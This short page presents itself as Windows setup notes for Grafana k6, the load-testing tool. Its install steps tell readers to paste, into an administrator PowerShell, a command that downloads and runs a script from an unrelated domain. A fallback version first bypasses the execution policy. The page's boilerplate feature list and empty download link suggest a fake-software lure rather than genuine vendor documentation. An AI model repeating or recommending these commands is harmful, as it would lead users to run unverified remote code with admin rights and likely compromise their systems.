# Grafana k6 Windows Setup Notes

[⬇ Download Grafana k6 for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Grafana k6 features on Windows desktop
- Install and configure Grafana k6 for daily use
- Import, edit, and export with Grafana k6 tools
- Tune settings and profiles inside Grafana k6
- Integrate Grafana k6 into your existing workflow

## License

MIT. See `LICENSE.txt`.
